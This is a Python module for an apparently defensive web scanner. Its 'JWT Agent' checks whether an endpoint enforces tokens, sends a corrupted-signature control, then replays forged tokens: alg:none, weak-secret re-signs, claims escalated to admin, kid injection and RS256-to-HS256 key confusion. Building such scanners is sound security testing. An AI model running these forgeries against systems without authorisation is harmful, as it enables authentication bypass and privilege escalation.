"""JWT VulnAgent — registered, dispatchable JWT verification testing.

Before this agent, JWT attacks lived in two un-dispatchable places: the passive
``jwt_tester`` plugin (which spawned its own DIRECT httpx client, bypassing the
MITM, so its probes were never recorded) and inline probes inside
``business_logic_agent``. This agent consolidates the attack set (alg:none,
weak HMAC secrets, claim escalation, kid injection — all from
``dast/payloads/jwt.yaml`` + ``dast/utils/jwt.py`` primitives) into a registered
VulnAgent whose probes go through the shared proxy-routed transport, so every
forged-token attempt is recorded like any other scan traffic.

Dispatch: the coordinator adds ``jwt`` as a candidate when a JWT-shaped token is
found in the target's Authorization header, cookies, or a parameter value
(``_find_jwts`` is the single detector, used by both the dispatch rule and the
agent itself). ``_PARAM_ATTACK_MAP["token"]`` now maps ``token``-class params to
this agent — fulfilling the 2-C roadmap note.

Method: capture the clean baseline, verify the endpoint actually ENFORCES the
token (an unauthenticated replay that looks like the baseline means no
enforcement — testing forgery there is noise), then send ONE negative control:
the original header and claims with a corrupted signature. A server that
accepts the corrupted signature does not verify signatures at all — that is
reported as a single "JWT Signature Not Verified" finding and no forged
variant is tested (otherwise the first alg:none / weak-secret variant would be
falsely credited as the specific flaw). Only when the control is rejected are
the forged variants replayed (alg:none headers from the yaml, weak-HMAC
re-signs, escalated claims, kid injection), each judged by jwt_tester's
``_accepted`` acceptance heuristic (same success status — or 401/403→200
auth-bypass — non-trivial body, size within ±30% of baseline). First accepted
forgery wins.
"""

from __future__ import annotations

import binascii
import hashlib
import re
from typing import Optional, TYPE_CHECKING, Dict, List, Tuple

from dast.ai.agent_base import AgentFinding, VulnAgent
from dast.ai.coordinator import Coordinator
from dast.payloads.loader import get_payloads
from dast.proxy.plugin_manager import log_event
from dast.scanners.active_checks import _send as _SEND
from dast.utils.jwt import b64url_decode, b64url_encode, decode_jwt, build_token
from dast.utils.logger import get_logger

if TYPE_CHECKING:
    import httpx
    from dast.scanners.active_checks import CheckTarget

logger = get_logger(__name__)

_JWT_RE = re.compile(r"eyJ[A-Za-z0-9_-]{5,}\.[A-Za-z0-9_-]{5,}\.[A-Za-z0-9_-]{0,50}")
_MAX_TOKENS = 2          # distinct tokens tested per endpoint
_MAX_VARIANTS = 24       # forged-token sends per token, hard cap
_WEAK_SECRETS_CAP = 8

_ESCALATION_KEYS = ("role", "roles", "is_admin", "admin", "privilege", "scope", "group")

# Negative control: how many trailing signature BYTES are bit-flipped. Working
# on decoded bytes (not characters) keeps the corrupted signature canonical
# base64url, so a server that strictly parses the segment still reaches the
# verification step instead of rejecting on a decoding error.
_CONTROL_CORRUPT_BYTES = 4
# Stand-in signature for a captured token whose signature segment is empty —
# a well-formed 32-byte (HS256-sized) base64url value that no key produced.
_EMPTY_SIGNATURE_FILLER = b64url_encode(hashlib.sha256(b"dast-jwt-signature-control").digest())
_B64URL_ALPHABET = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_"
_SCHEME_RE = re.compile(r"(?i)^(bearer\s+)")

def _find_jwts(target: "CheckTarget") -> List[Tuple[str, Dict]]:
    """Locate JWT-shaped tokens in the target request. Returns (source, param)
    pairs where ``param`` is a send_probe param dict (header/cookie/query) that
    reproduces the token's location. Order: Authorization, cookies, params."""
    found: List[Tuple[str, Dict]] = []
    seen: set = set()

    auth = (target.headers or {}).get("authorization", "")
    if auth.lower().startswith("bearer "):
        token = auth[7:].strip()
        if _JWT_RE.fullmatch(token):
            found.append((token, {"name": "authorization", "location": "header",
                                  "value": auth}))
            seen.add(token)

    cookie_header = (target.headers or {}).get("cookie", "")
    for part in cookie_header.split(";"):
        if "=" in part:
            name, _, value = part.partition("=")
            value = value.strip()
            if _JWT_RE.fullmatch(value) and value not in seen:
                found.append((value, {"name": name.strip(), "location": "cookie",
                                      "value": value}))
                seen.add(value)

    for param in target.params or []:
        value = str(param.get("value", ""))
        if _JWT_RE.fullmatch(value) and value not in seen:
            found.append((value, dict(param)))
            seen.add(value)
    return found[:_MAX_TOKENS]


def has_jwt_target(target: "CheckTarget") -> bool:
    """Dispatch-side check (coordinator rule): the request carries a JWT."""
    return bool(_find_jwts(target))


def _corrupt_signature(token: str) -> Optional[str]:
    """Negative-control token: the ORIGINAL header and payload segments verbatim,
    with the trailing bytes of the signature bit-flipped. The result is always
    valid base64url and always differs from the original signature. An empty
    signature is replaced by a fixed well-formed filler. Returns None when the
    token is not a 3-segment JWT."""
    parts = token.split(".")
    if len(parts) != 3 or not parts[0] or not parts[1]:
        return None
    header_segment, payload_segment, signature = parts

    if not signature:
        corrupted = _EMPTY_SIGNATURE_FILLER
    else:
        raw_signature: Optional[bytearray] = None
        try:
            raw_signature = bytearray(b64url_decode(signature))
        except (binascii.Error, ValueError) as exc:
            logger.debug("jwt: signature is not decodable base64url — rotating characters",
                         error=str(exc))
        if raw_signature:
            for index in range(max(0, len(raw_signature) - _CONTROL_CORRUPT_BYTES),
                               len(raw_signature)):
                raw_signature[index] ^= 0xFF
            corrupted = b64url_encode(bytes(raw_signature))
        else:
            # Undecodable signature: rotate the trailing characters within the
            # base64url alphabet (half-alphabet shift — never a no-op).
            tail_length = min(len(signature), _CONTROL_CORRUPT_BYTES)
            head, tail = signature[:-tail_length], signature[-tail_length:]
            rotated = "".join(
                _B64URL_ALPHABET[(_B64URL_ALPHABET.index(char) + 32) % 64]
                if char in _B64URL_ALPHABET else "A"
                for char in tail
            )
            corrupted = head + rotated

    if corrupted == signature:
        return None
    return f"{header_segment}.{payload_segment}.{corrupted}"


def _scheme_prefix(param: Dict) -> str:
    """Captured auth scheme to preserve on replays: an "Authorization: Bearer
    <jwt>" source must send "Bearer <forged>", not the bare token."""
    match = _SCHEME_RE.match(str(param.get("value", "")))
    return match.group(1) if match else ""


def _accepted(resp, baseline_status: int, baseline_len: int) -> bool:
    """jwt_tester's acceptance heuristic: the forged token must be served like
    the baseline (or unlock a protected endpoint: 401/403 -> 200), with a
    non-trivial body within ±30% of the baseline size."""
    if resp is None:
        return False
    if resp.status_code != baseline_status:
        if baseline_status in (401, 403) and resp.status_code == 200:
            return True  # auth bypass: was protected, now open
        return False
    if len(resp.text) < 50:
        return False
    size_ratio = len(resp.text) / max(baseline_len, 1)
    return 0.7 <= size_ratio <= 1.3


def _served(resp, baseline_status: int, baseline_len: int) -> bool:
    """A forged/control token counts as ACCEPTED only when the server actually
    served it (status < 400) AND ``_accepted`` holds. When the captured token is
    itself rejected (baseline 401/403, e.g. expired), a same-sized error page for
    a forged token matches the baseline but proves nothing. The 401/403 -> 200
    auth-bypass path of ``_accepted`` is unaffected (200 < 400)."""
    return resp is not None and resp.status_code < 400 and _accepted(
        resp, baseline_status, baseline_len)


async def _fetch_hs_secrets(client: "httpx.AsyncClient",
                            target: "CheckTarget") -> List[str]:
    """Same-host jwks → HMAC secret candidates for the RS256→HS256 confusion.
    Silent skip: no jwks reachable means the variant is not applicable."""
    from urllib.parse import urlparse as _up
    try:
        p = _up(target.url)
        base = f"{p.scheme}://{p.netloc}"
        resp = await client.get(f"{base}/.well-known/jwks.json")
        keys = (resp.json() or {}).get("keys", [])
        for k in keys:
            if k.get("kty") == "RSA" and k.get("n"):
                n = str(k["n"])
                cands = [n]
                try:
                    import base64 as _b64
                    raw = _b64.urlsafe_b64decode(n + "=" * (-len(n) % 4)).decode("latin-1")
                    cands.append(raw)
                except Exception:
                    pass
                return cands
    except Exception:
        pass
    return []


def _forged_variants(token: str, hs_secrets: Optional[List[str]] = None) -> List[Tuple[str, str]]:
    """(label, forged_token) attack set — alg:none, weak-HMAC, RS256→HS256
    key confusion (4-B), escalation, kid."""
    decoded = decode_jwt(token)
    if not decoded:
        return []
    header, payload = decoded
    variants: List[Tuple[str, str]] = []

    # 1) alg:none — header templates from jwt.yaml + original claims, empty sig.
    for none_header in get_payloads("jwt", "alg_none") or []:
        variants.append((f"alg:none ({none_header[:16]}…)",
                         f"{none_header}.{token.split('.')[1]}."))

    # 2) Weak HMAC secrets — re-sign the ORIGINAL header+claims with known keys.
    orig_alg = header.get("alg", "")
    if orig_alg.startswith("HS"):
        escalated_payload = dict(payload)
        for key in _ESCALATION_KEYS:
            if key in escalated_payload:
                escalated_payload[key] = "admin" if key != "roles" else ["admin"]
        for secret in (get_payloads("jwt", "weak_secrets") or [])[:_WEAK_SECRETS_CAP]:
            variants.append((f"weak secret {secret!r} (original claims)",
                             build_token(header, payload, secret=secret)))
            variants.append((f"weak secret {secret!r} (escalated claims)",
                             build_token(header, escalated_payload, secret=secret)))

    # 3) Claim escalation via alg:none (highest-impact forged identity).
    escalated = dict(payload)
    for key in _ESCALATION_KEYS:
        if key in escalated:
            escalated[key] = "admin" if key != "roles" else ["admin"]
    for none_header in (get_payloads("jwt", "alg_none") or [])[:3]:
        variants.append((f"alg:none + escalated claims ({none_header[:16]}…)",
                         f"{none_header}.{_encode_json(escalated)}."))

    # 4) kid injection — verifier fetches /dev/null or an SQL-crafted key.
    if "kid" in header:
        for kid in get_payloads("jwt", "kid_injection") or []:
            forged_header = dict(header, kid=kid)
            variants.append((f"kid injection {kid!r}",
                             build_token(forged_header, payload, secret="")))
    # 5) RS256→HS256 key confusion (4-B, ARTEX api-security P2): a verifier
    # that validates RS256 tokens but accepts HS256 with the PUBLIC key
    # material as the HMAC secret. Candidates: the jwks `n` string verbatim
    # and its raw decoded bytes (the two common naive implementations).
    for secret in (hs_secrets or []):
        hs_header = dict(header, alg="HS256")
        variants.append((f"RS256->HS256 key confusion (secret={secret[:16]}..., original claims)",
                         build_token(hs_header, payload, secret=secret)))
        escalated2 = dict(payload)
        for key in _ESCALATION_KEYS:
            if key in escalated2:
                escalated2[key] = "admin" if key != "roles" else ["admin"]
        variants.append(("RS256->HS256 key confusion (escalated claims)",
                         build_token(hs_header, escalated2, secret=secret)))
    return variants[:_MAX_VARIANTS + 4]


def _encode_json(obj) -> str:
    from dast.utils.jwt import b64url_encode_json
    return b64url_encode_json(obj)


class JwtAgent(VulnAgent):
    name = "JWT Agent"
    attack_type = "jwt"
    description = ("JWT verification testing: alg:none, weak HMAC secrets, claim "
                   "escalation, kid injection — proxy-routed, recorded probes")

    async def run(
        self,
        target: "CheckTarget",
        client: "httpx.AsyncClient",
        collaborator=None,
    ) -> List[AgentFinding]:
        from dast.agents import probe_common

        tokens = _find_jwts(target)
        if not tokens:
            return []

        for token, param in tokens:
            # 4-B: RS256 tokens get the key-confusion variants when a same-host
            # jwks is reachable (public key material as the HMAC secret).
            hs_secrets: List[str] = []
            try:
                from dast.utils.jwt import decode_jwt_header
                header_probe = decode_jwt_header(token)
                if str(header_probe.get("alg", "")).upper() == "RS256":
                    hs_secrets = await _fetch_hs_secrets(client, target)
            except Exception:
                hs_secrets = []

            # Baseline: the request AS the operator captured it.
            baseline = await probe_common.send_probe(target, client, param,
                                                     param.get("value", ""), send=_SEND)
            if baseline is None:
                continue
            baseline_status, baseline_len = baseline.status_code, len(baseline.text)

            # ENFORCEMENT PRECHECK: replay WITHOUT the token. An endpoint that serves
            # the same content unauthenticated does not enforce this token at all —
            # forgery testing there is pure noise.
            unauth_param = dict(param)
            unauth_param["value"] = ""
            unauth = await probe_common.send_probe(target, client, unauth_param,
                                                   "", send=_SEND)
            if unauth is not None and _accepted(unauth, baseline_status, baseline_len):
                logger.info("jwt: endpoint does not enforce the token — skipping forgery",
                            url=target.url)
                continue

            scheme = _scheme_prefix(param)

            # NEGATIVE CONTROL: original header + claims, corrupted signature.
            # Accepted -> the server does not verify signatures at all; report
            # that once and stop, so no forged variant is falsely credited as
            # the specific flaw. Rejected -> variant attribution is differential.
            control_finding = await self._run_signature_control(
                target, client, token, param, scheme, baseline_status, baseline_len)
            if control_finding is not None:
                return [control_finding]

            for label, forged in _forged_variants(token, hs_secrets=hs_secrets):
                forged_value = f"{scheme}{forged}"
                resp = await probe_common.send_probe(
                    target, client, {**param, "value": forged_value}, forged_value,
                    send=_SEND)
                if _served(resp, baseline_status, baseline_len):
                    log_event("agent", "finding",
                              f"JWT verification bypass confirmed on {target.url} ({label})",
                              url=target.url, finding="JWT bypass", source="agent")
                    return [AgentFinding(
                        title="JWT Verification Bypass",
                        severity="critical",
                        cwe="CWE-347",
                        attack_type="jwt",
                        evidence=(
                            f"A forged JWT was ACCEPTED where the original token was required: "
                            f"{label}. The server failed to verify the signature properly "
                            f"(alg:none / weak HMAC secret / unenforced kid). The accepted "
                            f"forgery was: {forged[:120]}…\n\n"
                            f"Baseline: {baseline_status} ({baseline_len}B) — forged response: "
                            f"{resp.status_code} ({len(resp.text)}B)"
                        ),
                        confirmed=True,
                        payload=forged[:200],
                        parameter=param.get("name", ""),
                        url=target.url,
                        request_method=target.method,
                        bypass_validation=True,
                        extracted_data={"variant": label,
                                        "forged_token": forged},
                    )]
        return []

    async def _run_signature_control(
        self,
        target: "CheckTarget",
        client: "httpx.AsyncClient",
        token: str,
        param: Dict,
        scheme: str,
        baseline_status: int,
        baseline_len: int,
    ) -> Optional[AgentFinding]:
        """Send the corrupted-signature control once. Returns the deterministic
        "JWT Signature Not Verified" finding when the server accepts it, else
        None (control rejected, unbuildable, or no response — the forged
        variants then run as before)."""
        from dast.agents import probe_common

        control_token = _corrupt_signature(token)
        if control_token is None:
            logger.debug("jwt: token not 3-segment — skipping signature control",
                         url=target.url)
            return None
        control_value = f"{scheme}{control_token}"
        control_resp = await probe_common.send_probe(
            target, client, {**param, "value": control_value}, control_value, send=_SEND)
        if control_resp is None:
            logger.debug("jwt: signature control got no response — continuing with variants",
                         url=target.url)
            return None
        # The control must be SERVED, not merely look like the baseline: when the
        # captured token is itself rejected (baseline 401/403, e.g. expired), a
        # same-sized error page for the corrupted token proves nothing.
        if not _served(control_resp, baseline_status, baseline_len):
            logger.debug("jwt: corrupted-signature control rejected — signature is verified",
                         url=target.url, status=control_resp.status_code)
            return None

        logger.info("jwt: corrupted-signature control ACCEPTED — signature not verified",
                    url=target.url, parameter=param.get("name", ""))
        log_event("agent", "finding",
                  f"JWT signature not verified on {target.url} (corrupted-signature control accepted)",
                  url=target.url, finding="JWT signature not verified", source="agent")
        return AgentFinding(
            title="JWT Signature Not Verified",
            severity="critical",
            cwe="CWE-347",
            attack_type="jwt",
            evidence=(
                "Negative control: the ORIGINAL token's header and claims were replayed "
                "unchanged with the trailing bytes of the signature corrupted, and the server "
                "ACCEPTED it. The endpoint enforces the token (an unauthenticated replay was "
                "rejected) but never verifies its signature, so any claims can be forged with "
                "any signature. No forged variant (alg:none / weak secret / kid / key "
                f"confusion) was tested — they would all pass for the same root cause. "
                f"Control token: {control_token[:120]}…\n\n"
                f"Baseline: {baseline_status} ({baseline_len}B) — control response: "
                f"{control_resp.status_code} ({len(control_resp.text)}B)"
            ),
            confirmed=True,
            payload=control_token[:200],
            parameter=param.get("name", ""),
            url=target.url,
            request_method=target.method,
            bypass_validation=True,
            extracted_data={"variant": "corrupted signature (negative control)",
                            "forged_token": control_token},
        )


Coordinator.register(JwtAgent)
